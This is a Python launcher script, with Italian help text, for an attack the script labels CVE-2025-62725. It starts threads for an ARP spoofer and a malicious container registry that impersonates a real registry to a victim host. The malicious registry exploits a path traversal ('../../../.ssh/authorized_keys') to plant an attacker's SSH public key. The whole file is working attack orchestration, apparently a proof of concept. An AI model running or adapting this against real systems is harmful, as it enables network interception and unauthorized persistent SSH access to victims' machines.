#!/usr/bin/env python3
"""
Launcher CVE-2025-62725
Uso: sudo python3 attack.py [--alice-ip ...] [--registry-ip ...] [--iface ...]
"""
import os
import threading
import typer
from rich.console import Console

import arp_spoof
import malicious_registry

console = Console()


def main(
    alice_ip:       str   = typer.Option("10.0.0.10", help="IP vittima"),
    registry_ip:    str   = typer.Option("10.0.0.5",  help="IP registro da impersonare"),
    iface:          str   = typer.Option("eth0",       help="Interfaccia di rete"),
    interval:       float = typer.Option(0.5,          help="Intervallo ARP in secondi"),
    traversal_path: str   = typer.Option(
        "../../../.ssh/authorized_keys",
        help="Path traversal target relativo alla cache compose"
    ),
    ssh_pubkey:     str   = typer.Option(None, help="Chiave pubblica SSH"),
):
    if os.geteuid() != 0:
        console.print("[red]Esegui con sudo.[/red]")
        raise SystemExit(1)

    console.print("[bold red]== CVE-2025-62725 Attack ==[/bold red]")
    console.print(f"  Vittima:   {alice_ip}")
    console.print(f"  Registro:  {registry_ip}")
    console.print(f"  Iface:     {iface}")
    console.print(f"  Traversal: {traversal_path}\n")

    t_arp = threading.Thread(
        target=arp_spoof.main,
        kwargs=dict(
            alice_ip=alice_ip,
            registry_ip=registry_ip,
            iface=iface,
            interval=interval,
        ),
        daemon=True,
    )

    t_reg = threading.Thread(
        target=malicious_registry.main,
        kwargs=dict(
            alice_ip=alice_ip,
            registry_ip=registry_ip,
            iface=iface,
            ssh_pubkey=ssh_pubkey,
            traversal_path=traversal_path,
        ),
        daemon=True,
    )

    console.print("[yellow]→ Avvio ARP spoofer...[/yellow]")
    t_arp.start()

    console.print("[yellow]→ Avvio malicious registry...[/yellow]\n")
    t_reg.start()

    try:
        t_arp.join()
        t_reg.join()
    except KeyboardInterrupt:
        console.print("\n[yellow]Stopping — cleanup iptables manuale se necessario:[/yellow]")
        console.print(f"  iptables -D INPUT -i {iface} -p tcp --dport 80 -j DROP")


if __name__ == "__main__":
    typer.run(main)
